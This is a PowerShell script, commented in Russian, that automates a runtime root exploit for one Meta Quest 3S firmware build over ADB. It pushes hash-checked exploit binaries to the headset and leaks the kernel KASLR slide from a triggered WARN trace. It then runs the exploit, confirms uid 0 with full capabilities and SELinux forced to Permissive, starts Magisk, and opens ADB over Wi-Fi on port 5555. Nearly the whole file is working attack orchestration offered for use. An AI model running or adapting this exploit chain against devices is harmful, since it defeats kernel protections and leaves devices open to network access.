#requires -Version 5.1
<#
    PryanikQuestROOT - автоматический runtime-root для Meta Quest 3S (panther).
    Поддерживается ТОЛЬКО: build 4183210031400610, kernel 5.10.252-ge3ce31dc3774.
    Логика повторяет RootFlow.java из KukiMisu (BUFFTER).
#>
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet('usb', 'wifi')]
    [string]$Mode,
    [string]$Ip = '',
    [string]$AdbPath = 'adb'
)

$ErrorActionPreference = 'Continue'

$script:Adb = $AdbPath
$script:Serial = ''
$script:LastAdbExit = 0

$DEVICE_NAME   = 'panther'
$DEVICE_BUILD  = '4183210031400610'
$DEVICE_KERNEL = '5.10.252-ge3ce31dc3774'
$STATIC_CTYPE  = [System.Convert]::ToUInt64('ffffffc009edf178', 16)
$MAX_SLIDE     = [System.Convert]::ToUInt64('3f0000000000', 16)
$SLIDE_MASK    = [System.Convert]::ToUInt64('1fffff', 16)

$ASSET_NAMES = @(
    'wq7x_run', 'wq7x_kprobe', 'buffter_payload.sh', 'session.sh', 'singularity_magisk.sh',
    'guard.sh', 'librootbeer_su.so', 'singularity-Magisk.apk', 'asuid', 'submount', 'fixdir',
    'rb_daemon', 'rb_su'
)

$EXPECTED_HASHES = @{
    'wq7x_run'               = '803c197d71654866a576daa7ef7ce1ac17ac93a5d4b7a68ecbb16250d5e2792e'
    'wq7x_kprobe'            = '343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82'
    'buffter_payload.sh'     = 'd16fbee12664b61578556a638b6a4c6c1060613051e412d0e1ce6ae4091883b3'
    'session.sh'             = '4d18e3ab95913e5c1eeb9577acfa50b59dc93b2ca594e1616289c041172ca809'
    'singularity_magisk.sh'  = '9be9239aca86544bbd06ff7311e07ea201045ac05cf47e5a2651473dd95db379'
    'guard.sh'               = 'a1987bfb408706e4b4480dfcc178362109af05e704adad0d60e98614a7cac98f'
    'librootbeer_su.so'      = 'cbf45960c2087c48b8e612e9bdec15fef161efa536d42be0eb57f1f0ab9dc04c'
    'singularity-Magisk.apk' = 'bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03'
    'asuid'                  = 'fa951279fb7f4aa598664a1813bc90e9b0116d00305cc625907e2d9c5df00df5'
    'submount'               = '699d02403ebe0fe36e0367292fd87bd056cce9a4dc99b5037e77db4d83bfebf1'
    'fixdir'                 = '7bd0b0ec1bcb0e2605a232a550c6991a2ca484e1b0610a88933e732f2d52066c'
    'rb_daemon'              = 'aa0235f228ecdd48d743d0f32bdd1d23567f865a11e6d9846c11d1887a23e3f9'
    'rb_su'                  = '9e43f3e238aebfd4c802a1ad57488a9d3fda839a3964d7507a77dd0fa1f35a5c'
}

function Write-Step {
    param([string]$Message)
    Write-Host ("[*] " + $Message) -ForegroundColor Cyan
}

function Fail {
    param([string]$Message)
    Write-Host ""
    Write-Host ("[ОШИБКА] " + $Message) -ForegroundColor Red
    exit 1
}

function Invoke-Adb {
    param([string[]]$AdbArgs)
    $out = & $script:Adb @AdbArgs 2>&1
    $script:LastAdbExit = $LASTEXITCODE
    if ($null -eq $out) { return '' }
    return (($out | ForEach-Object { "$_" }) -join "`n")
}

function Invoke-DeviceShell {
    param([string]$Command)
    # Многострочные команды уходят в sh на шлеме: CRLF (например, из скачанного с GitHub zip) ломает
    # разбор '2>&1' (mksh видит '2>&1\r'), поэтому перед отправкой приводим строки к LF.
    $Command = $Command.Replace("`r`n", "`n").Replace("`r", "`n")
    return (Invoke-Adb -AdbArgs @('-s', $script:Serial, 'shell', $Command))
}

function Get-Marked {
    param([string]$Text, [string]$Name)
    $m = [regex]::Match($Text, "(?m)^" + [regex]::Escape($Name) + "=(.*)$")
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return ''
}

function Get-TailText {
    param([string]$Text, [int]$Count)
    $lines = @($Text -split "`r?`n" | Where-Object { $_.Trim() -ne '' })
    if ($lines.Count -le $Count) { return ($lines -join "`n") }
    return (($lines | Select-Object -Last $Count) -join "`n")
}

function Get-DeviceFileName {
    param([string]$Asset)
    if ($Asset -eq 'buffter_payload.sh') { return 'cranberry_payload.sh' }
    return $Asset
}

function Get-FilterWarn {
    param([string]$LogText)
    $lines = $LogText -split "`r?`n"
    $blocks = New-Object System.Collections.ArrayList
    $cur = $null
    foreach ($line in $lines) {
        $t = $line.TrimEnd()
        if ($t -match 'WARNING: CPU:') {
            if ($null -ne $cur) { [void]$blocks.Add($cur) }
            $stamp = ''
            $m = [regex]::Match($t, '^(\d\d-\d\d \d\d:\d\d:\d\d)')
            if ($m.Success) { $stamp = $m.Groups[1].Value }
            $cur = @{
                Preds = ($t -match 'process_preds\+0x6c8')
                Comm  = $false
                X28   = [uint64]0
                Stamp = $stamp
            }
        } elseif ($null -ne $cur) {
            if ($t -match '---\[ end trace') {
                [void]$blocks.Add($cur)
                $cur = $null
            } else {
                if ($t -match 'Comm: wq7x_kprobe') { $cur.Comm = $true }
                $mx = [regex]::Match($t, 'x28:\s*([0-9a-fA-F]{8,16})')
                if ($mx.Success) {
                    $cur.X28 = [System.Convert]::ToUInt64($mx.Groups[1].Value, 16)
                }
            }
        }
    }
    if ($null -ne $cur) { [void]$blocks.Add($cur) }

    $good = @($blocks | Where-Object { $_.Preds -and $_.Comm -and ($_.X28 -ne [uint64]0) -and ($_.Stamp -ne '') })
    if ($good.Count -eq 0) { return $null }
    return $good[$good.Count - 1]
}

function Enable-WifiAdb {
    # После рута по USB включает ADB по Wi-Fi (порт 5555) и подключается.
    if ($Mode -ne 'usb') { return }
    Write-Step "Включаю ADB по Wi-Fi..."
    $ipOut = Invoke-DeviceShell -Command "ip -f inet addr show wlan0 2>/dev/null"
    $m = [regex]::Match($ipOut, 'inet\s+([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)')
    if (-not $m.Success) {
        Write-Host "    Не удалось определить IP шлема (wlan0). Пропускаю включение ADB по Wi-Fi." -ForegroundColor Yellow
        return
    }
    $ip = $m.Groups[1].Value
    $tp = Invoke-Adb -AdbArgs @('-s', $script:Serial, 'tcpip', '5555')
    Write-Host ("    " + (($tp -replace "`r?`n", ' | ').Trim())) -ForegroundColor Gray
    Start-Sleep -Seconds 2
    $conn = Invoke-Adb -AdbArgs @('connect', ($ip + ':5555'))
    Write-Host ("    " + (($conn -replace "`r?`n", ' | ').Trim())) -ForegroundColor Gray
    $devOut = Invoke-Adb -AdbArgs @('devices')
    if ($devOut -match ('(?m)^' + [regex]::Escape($ip) + ':5555\s+device\s*$')) {
        Write-Host ("    ADB по Wi-Fi включён: " + $ip + ":5555") -ForegroundColor Green
        Write-Host ("    Теперь можно без кабеля: adb connect " + $ip + ":5555") -ForegroundColor Green
    } else {
        Write-Host ("    ADB по Wi-Fi не подключился автоматически. Вручную: adb connect " + $ip + ":5555") -ForegroundColor Yellow
    }
}

# ---------------------------------------------------------------- banner
Write-Host "============================================================" -ForegroundColor DarkGray
Write-Host "  PryanikQuestROOT - root для Meta Quest 3S (panther)" -ForegroundColor White
Write-Host "  Поддерживается ТОЛЬКО: build 4183210031400610 / kernel 5.10.252-ge3ce31dc3774" -ForegroundColor Yellow
Write-Host "============================================================" -ForegroundColor DarkGray
Write-Host ""

# ---------------------------------------------------------------- device
if ($Mode -eq 'usb') {
    Write-Step "Ищу шлем по USB (adb devices)..."
    $devOut = Invoke-Adb -AdbArgs @('devices')
    $deviceLines = @()
    $netLines = @()
    foreach ($l in ($devOut -split "`r?`n")) {
        if ($l -match '^(\S+)\s+device\s*$') {
            $ser = $Matches[1]
            if ($ser -match ':' -or $ser -match '_adb-tls-connect') { $netLines += $ser } else { $deviceLines += $ser }
        }
    }
    if ($deviceLines.Count -eq 0) {
        Write-Host $devOut -ForegroundColor DarkGray
        if ($netLines.Count -gt 0) {
            Fail ("Шлем по USB не найден, но есть устройство по сети: " + ($netLines -join ', ') + ". Выберите в меню пункт 2 (Wi-Fi).")
        }
        Fail "Шлем по USB не найден в состоянии 'device'. Подключите кабель, включите отладку по USB и разрешите отладку на шлеме (окно 'Allow USB debugging')."
    }
    if ($deviceLines.Count -gt 1) {
        Fail ("Найдено несколько USB-устройств: " + ($deviceLines -join ', ') + ". Оставьте подключённым только шлем.")
    }
    $script:Serial = $deviceLines[0]
    Write-Host ("    Устройство: " + $script:Serial)
} else {
    $ipText = $Ip.Trim()
    if ($ipText -eq '') { Fail "IP шлема не указан." }
    $candidates = @()
    if ($ipText -match ':') {
        $candidates += $ipText
    } else {
        $mdns = Invoke-Adb -AdbArgs @('mdns', 'services')
        foreach ($m in [regex]::Matches($mdns, '([0-9]{1,3}(?:\.[0-9]{1,3}){3}):(\d+)')) {
            if ($m.Value.StartsWith($ipText + ':')) { $candidates += $m.Value }
        }
        $candidates += ($ipText + ':5555')
    }
    $connected = ''
    foreach ($cand in @($candidates | Select-Object -Unique)) {
        Write-Step ("Подключаюсь по Wi-Fi к " + $cand + "...")
        $conn = Invoke-Adb -AdbArgs @('connect', $cand)
        Write-Host ("    " + ($conn -replace "`r?`n", ' | '))
        $devOut = Invoke-Adb -AdbArgs @('devices')
        if ($devOut -match ('(?m)^' + [regex]::Escape($cand) + '\s+device\s*$')) { $connected = $cand; break }
    }
    if ($connected -eq '') {
        Fail ("Не удалось подключиться к шлему по IP " + $ipText + ". Включите на шлеме беспроводную отладку (Wireless ADB в разделе Для разработчиков), убедитесь, что шлем в той же Wi-Fi сети, и повторите. Если беспроводная отладка не включена: подключите USB и выполните 'adb tcpip 5555'.")
    }
    $script:Serial = $connected
    Write-Host ("    Подключено: " + $script:Serial)
}

# ---------------------------------------------------------------- precheck
Write-Step "Читаю свойства шлема и проверяю версию..."
$preCmd = @'
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo DEVICE=$(getprop ro.product.device)
echo KERNEL=$(uname -r)
echo BUILD=$(getprop ro.build.version.incremental)
echo SHELL_ID=$(id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo SU_ID=$(timeout 10 su -c id 2>/dev/null)
echo PREV_BOOT=$(head -n 1 /data/local/tmp/buffter_exploit.log 2>/dev/null)
echo APP_BOOT_MARKER=$(cat /data/local/tmp/buffter_app_boot_marker 2>/dev/null)
echo PROCS_BEGIN
ps -A -o pid,args
echo PROCS_END
'@
$pre = Invoke-DeviceShell -Command $preCmd
if ($pre.Trim() -eq '') { Fail "Не удалось прочитать свойства шлема через ADB." }

$bootId = Get-Marked $pre 'BOOT_ID'
if ($bootId -notmatch '^[0-9a-fA-F-]{8,64}$') { Fail ("Не удалось прочитать boot id шлема (значение: '" + $bootId + "').") }

$device = Get-Marked $pre 'DEVICE'
$kernel = Get-Marked $pre 'KERNEL'
$build  = Get-Marked $pre 'BUILD'
Write-Host ("    Модель: {0} | Ядро: {1} | Сборка: {2} | Boot: {3}" -f $device, $kernel, $build, $bootId)

if ($device -ne $DEVICE_NAME) {
    Fail ("Root поддерживается ТОЛЬКО для Meta Quest 3S (panther). Это устройство сообщает: '" + $device + "'. Остановлено.")
}
if ($kernel -ne $DEVICE_KERNEL) {
    Fail ("Root поддерживается ТОЛЬКО для ядра " + $DEVICE_KERNEL + ". Шлем сообщает: '" + $kernel + "'. Остановлено.")
}
if ($build -ne $DEVICE_BUILD) {
    Fail ("Root поддерживается ТОЛЬКО для сборки " + $DEVICE_BUILD + ". Шлем сообщает: '" + $build + "'. Остановлено.")
}
Write-Host "    Версия подходит: Meta Quest 3S, нужные сборка и ядро." -ForegroundColor Green

$shellIdText = Get-Marked $pre 'SHELL_ID'
$suId    = Get-Marked $pre 'SU_ID'
if (($shellIdText -match 'uid=0') -or ($suId -match 'uid=0')) {
    Write-Host ""
    Write-Host "[=] Root уже активен на этой загрузке." -ForegroundColor Green
    if ($suId -ne '') { Write-Host ("    " + $suId) } else { Write-Host ("    " + $shellIdText) }
    Enable-WifiAdb
    exit 0
}

$appMarker = Get-Marked $pre 'APP_BOOT_MARKER'
if ($appMarker -eq $bootId) {
    Fail "На этой загрузке эксплойт уже запускался (boot marker). Перезагрузите шлем и повторите."
}
$prevBoot = Get-Marked $pre 'PREV_BOOT'
if ($prevBoot -match ('BOOT_ID actual=' + [regex]::Escape($bootId))) {
    Fail "На этой загрузке эксплойт уже запускался (по логу buffter_exploit.log). Перезагрузите шлем и повторите."
}

$enforce    = Get-Marked $pre 'ENFORCE'
$enforceRaw = Get-Marked $pre 'ENFORCE_RAW'
if (($enforce -ne 'Enforcing') -or ($enforceRaw -ne '1')) {
    Fail ("SELinux перед запуском: " + $enforce + " (raw=" + $enforceRaw + "). Нужно свежее состояние Enforcing — перезагрузите шлем и повторите.")
}

$pm = [regex]::Match($pre, '(?s)PROCS_BEGIN\r?\n(.*?)\r?\n?PROCS_END')
if ($pm.Success) {
    $busy = @($pm.Groups[1].Value -split "`r?`n" | Where-Object { $_ -match 'wq7x_run|wq7x_kprobe' })
    if ($busy.Count -gt 0) {
        Fail ("Уже работает другой процесс эксплойта: " + ($busy -join '; ') + ". Дождитесь окончания или перезагрузите шлем.")
    }
}

# ---------------------------------------------------------------- payload check
$payloadDir = Join-Path $PSScriptRoot 'payload'
if (-not (Test-Path -LiteralPath $payloadDir)) {
    Fail ("Не найдена папка payload рядом со скриптом: " + $payloadDir)
}

Write-Step "Проверяю целостность payload (SHA-256)..."
foreach ($a in $ASSET_NAMES) {
    $f = Join-Path $payloadDir $a
    if (-not (Test-Path -LiteralPath $f)) { Fail ("В папке payload отсутствует файл: " + $a) }
    $h = (Get-FileHash -LiteralPath $f -Algorithm SHA256).Hash.ToLowerInvariant()
    if ($h -ne $EXPECTED_HASHES[$a]) {
        Fail ("Хэш файла payload не совпадает: " + $a + " (получен " + $h + ")")
    }
}
Write-Host "    Все 13 файлов на месте, хэши совпадают."

Write-Step "Копирую payload в /data/local/tmp..."
foreach ($a in $ASSET_NAMES) {
    $local = Join-Path $payloadDir $a
    $dn = Get-DeviceFileName $a
    $pushOut = Invoke-Adb -AdbArgs @('-s', $script:Serial, 'push', $local, ('/data/local/tmp/' + $dn))
    if ($script:LastAdbExit -ne 0) { Fail ("adb push не удался для " + $a + ": " + $pushOut) }
}

$stageCmd = @'
cd /data/local/tmp || exit 1
mkdir -p rb 2>/dev/null
chmod 0777 /data/local/tmp /data/local/tmp/rb 2>/dev/null
chmod 755 wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh asuid submount fixdir rb_daemon rb_su
chmod 644 librootbeer_su.so singularity-Magisk.apk
rm -f buffter_exploit.log buffter_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
: > session.log
: > rootbeer_payload_result
: > rootbeer_result
: > rootbeer_daemon.log
: > rootbeer_guard.log
chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
sha256sum wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh librootbeer_su.so singularity-Magisk.apk asuid submount fixdir rb_daemon rb_su
echo STAGE_DONE
'@
$st = Invoke-DeviceShell -Command $stageCmd
if ($st -notmatch 'STAGE_DONE') { Fail ("Не удалось подготовить файлы на шлеме: " + $st) }
$got = @{}
foreach ($ln in ($st -split "`r?`n")) {
    $mm = [regex]::Match($ln.Trim(), '^([0-9a-fA-F]{64})\s+(\S+)$')
    if ($mm.Success) { $got[$mm.Groups[2].Value] = $mm.Groups[1].Value.ToLowerInvariant() }
}
foreach ($a in $ASSET_NAMES) {
    $dn = Get-DeviceFileName $a
    if (-not $got.ContainsKey($dn)) {
        # Повторная одиночная проверка: общий вывод sha256sum мог потерять строку.
        $one = Invoke-DeviceShell -Command ('sha256sum /data/local/tmp/' + $dn)
        $mm = [regex]::Match($one.Trim(), '^([0-9a-fA-F]{64})\s+(\S+)$')
        if ($mm.Success) { $got[$dn] = $mm.Groups[1].Value.ToLowerInvariant() }
    }
    if (-not $got.ContainsKey($dn)) { Fail ("На шлеме не найден файл " + $dn) }
    if ($got[$dn] -ne $EXPECTED_HASHES[$a]) { Fail ("Хэш на шлеме не совпал: " + $dn) }
}
Write-Host "    Файлы подготовлены, SHA-256 на шлеме совпадают."

$markerCmd = @'
printf '%s\n' '__BOOTID__' > /data/local/tmp/buffter_app_boot_marker || exit 1
test "$(cat /data/local/tmp/buffter_app_boot_marker)" = '__BOOTID__' || exit 1
echo BOOT_MARKER_SET
'@
$markerCmd = $markerCmd.Replace('__BOOTID__', $bootId)
$mk = Invoke-DeviceShell -Command $markerCmd
if ($mk -notmatch 'BOOT_MARKER_SET') { Fail ("Не удалось записать boot-marker: " + $mk) }

# ---------------------------------------------------------------- KASLR probe
Write-Step "Проба KASLR (wq7x_kprobe)..."
$probeCmd = @'
echo PROBE_START=$(date '+%m-%d %H:%M:%S')
cd /data/local/tmp || exit 1
timeout -k 2 30 ./wq7x_kprobe >buffter_kaslr.log 2>&1
echo FILTERPROBE_RC=$?
echo ===KERNEL_TAIL===
logcat -b kernel -d -t 512
'@
$probeOut = ''
$probeRc = ''
for ($probeTry = 1; $probeTry -le 3; $probeTry++) {
    $probeOut = Invoke-DeviceShell -Command $probeCmd
    $probeRc = Get-Marked $probeOut 'FILTERPROBE_RC'
    if ($probeRc -eq '0') { break }
    Write-Host ("    Проба не удалась (код " + $probeRc + "), повтор " + $probeTry + " из 3...") -ForegroundColor Yellow
    Start-Sleep -Seconds 2
}
if ($probeRc -ne '0') { Fail ("wq7x_kprobe завершился с кодом " + $probeRc + ". Перезагрузите шлем и повторите.") }
$probeStart = Get-Marked $probeOut 'PROBE_START'
if ($probeStart -eq '') { Fail "Не удалось получить время старта пробы. Перезагрузите шлем и повторите." }

$ktIdx = $probeOut.IndexOf('===KERNEL_TAIL===')
if ($ktIdx -ge 0) { $kernelTail = $probeOut.Substring($ktIdx + '===KERNEL_TAIL==='.Length) } else { $kernelTail = $probeOut }

$warn = Get-FilterWarn -LogText $kernelTail
if ($null -eq $warn) { Fail "Проба не дала свежего WARNING process_preds+0x6c8 с Comm: wq7x_kprobe. Перезагрузите шлем и повторите." }
if ($warn.Stamp -lt $probeStart) { Fail ("Найден устаревший WARN (" + $warn.Stamp + "), новее старта пробы (" + $probeStart + ") нет. Перезагрузите шлем и повторите.") }
$rawX28 = [uint64]$warn.X28
if ($rawX28 -le $STATIC_CTYPE) { Fail ("x28=" + $rawX28.ToString('x') + " меньше статического _ctype. Перезагрузите шлем.") }
$slide = $rawX28 - $STATIC_CTYPE
if (($slide -band $SLIDE_MASK) -ne [uint64]0) { Fail ("Slide не выровнен на 2 МиБ: " + $slide.ToString('x') + ". Перезагрузите шлем.") }
if (($slide -eq [uint64]0) -or ($slide -gt $MAX_SLIDE)) { Fail ("Slide неправдоподобен: " + $slide.ToString('x') + ". Перезагрузите шлем.") }
$slideHex = $slide.ToString('x')
Write-Host ("    WARN " + $warn.Stamp + ", x28=" + $rawX28.ToString('x') + ", slide=" + $slideHex) -ForegroundColor Gray

# ---------------------------------------------------------------- exploit
Write-Step "Запускаю эксплойт (одна попытка на эту загрузку)..."
$exploitCmd = @'
cd /data/local/tmp || exit 1
rm -f buffter_exploit.log
setsid sh -c './wq7x_run 16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5 __SLIDE__ >buffter_exploit.log 2>&1; echo EXPLOIT_RC=$? >>buffter_exploit.log' >/dev/null 2>&1 </dev/null &
echo EXPLOIT_STARTED=$!
'@
$exploitCmd = $exploitCmd.Replace('__SLIDE__', $slideHex)
$startOut = Invoke-DeviceShell -Command $exploitCmd
if ($startOut -notmatch 'EXPLOIT_STARTED=') { Fail ("Не удалось запустить эксплойт: " + $startOut) }

Write-Host "    Эксплойт запущен. Ждём завершения (до 15 минут, не отключайте шлем)..."
$deadline = (Get-Date).AddSeconds(900)
$log = ''
$finished = $false
while ((Get-Date) -lt $deadline) {
    Start-Sleep -Seconds 2
    $log = Invoke-DeviceShell -Command 'cat /data/local/tmp/buffter_exploit.log 2>/dev/null'
    if (($log -match 'BUFFTER_PAYLOAD_DONE') -or ($log -match 'EXPLOIT_RC=')) { $finished = $true; break }
}
if (-not $finished) {
    Fail ("Эксплойт не завершился за 15 минут. Последние строки лога:`n" + (Get-TailText $log 12) + "`nПерезагрузите шлем и повторите.")
}
if ($log -notmatch 'BUFFTER_PAYLOAD_DONE rc=0') {
    Fail ("Эксплойт завершился без успешного маркера BUFFTER_PAYLOAD_DONE rc=0. Хвост лога:`n" + (Get-TailText $log 15) + "`nПерезагрузите шлем и повторите.")
}
if ($log -notmatch 'SESSION_RC=0') { Fail "В логе эксплойта нет SESSION_RC=0. Перезагрузите шлем и повторите." }
if (($log -notmatch 'STAGE1_LEAK') -or ($log -notmatch 'STAGE2_FINAL_ARMED')) {
    Fail "В логе эксплойта нет маркеров STAGE1_LEAK / STAGE2_FINAL_ARMED. Перезагрузите шлем и повторите."
}
if (-not [regex]::IsMatch($log, '(?m)^KASLR slide=(?:0x)?' + [regex]::Escape($slideHex) + '(\s|$)')) {
    Fail ("Эксплойт не использовал вычисленный slide " + $slideHex + ". Перезагрузите шлем и повторите.")
}
if ($log -notmatch 'CapEff:\s*000001ffffffffff') { Fail "Лог эксплойта не показывает полный набор capabilities (CapEff=000001ffffffffff)." }
if ($log -notmatch '(?m)^BRIDGE_ENFORCE_RAW=0\s*$') { Fail "Лог эксплойта не показывает SELinux enforce=0." }
if ($log -notmatch '(?m)^BRIDGE_GETENFORCE_AFTER=Permissive\s*$') { Fail "Лог эксплойта не показывает SELinux Permissive после сессии." }

$proofRe = '^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== buffter payload bridge =====|BUFFTER_PAYLOAD_START|BRIDGE_PID=|uid=0\(root\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|BUFFTER_PAYLOAD_DONE|EXPLOIT_RC=)'
Write-Host "    --- ключевые строки лога эксплойта ---" -ForegroundColor DarkGray
foreach ($ln in ($log -split "`r?`n")) {
    if ($ln -match $proofRe) { Write-Host ("    " + $ln) }
}

# ---------------------------------------------------------------- verify
Write-Step "Проверяю root..."
$verifyCmd = @'
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo MAGISKD=$(pidof magiskd)
ls -l /system/bin/su /system/bin/magisk 2>/dev/null
cat /data/local/tmp/rootbeer_result 2>/dev/null
'@
$ver = Invoke-DeviceShell -Command $verifyCmd
if ((Get-Marked $ver 'BOOT_ID') -ne $bootId) { Fail "Шлем перезагрузился во время выполнения. Запустите скрипт заново." }
$vEnforce = Get-Marked $ver 'ENFORCE'
$vEnforceRaw = Get-Marked $ver 'ENFORCE_RAW'
if (($vEnforce -ne 'Permissive') -or ($vEnforceRaw -ne '0')) {
    Fail ("SELinux после эксплойта: " + $vEnforce + " (raw=" + $vEnforceRaw + "), ожидалось Permissive/0.")
}
if ($ver -notmatch 'ROOTBEER_RESULT=1') { Fail "В /data/local/tmp/rootbeer_result нет ROOTBEER_RESULT=1." }
$magiskd = Get-Marked $ver 'MAGISKD'
if ($magiskd -eq '') { Fail "Процесс magiskd не запущен." }
$suOut = Invoke-DeviceShell -Command 'su -c id'
if ($suOut -notmatch 'uid=0') { Fail ("su -c id не вернул uid=0: " + $suOut) }
$grantOut = Invoke-DeviceShell -Command 'pm grant com.pryanik.questroot android.permission.WRITE_SECURE_SETTINGS'
if ($grantOut.Trim() -eq '') {
    Write-Host "    Право WRITE_SECURE_SETTINGS выдано приложению PryanikQuestROOT."
} else {
    Write-Host ("    pm grant: " + $grantOut.Trim())
}

Write-Host ""
Write-Host "============================================================" -ForegroundColor Green
Write-Host "  ROOT ПОЛУЧЕН!" -ForegroundColor Green
Write-Host "============================================================" -ForegroundColor Green
Write-Host ("    " + $suOut.Trim())
Write-Host ("    magiskd pid: " + $magiskd + ", SELinux: " + $vEnforce)
Write-Host ""
Write-Host "Root рантаймовый: разделы не изменяются, после перезагрузки шлема root пропадёт."
Write-Host "На этой загрузке повторный запуск невозможен (одна попытка на boot)."
Enable-WifiAdb
exit 0
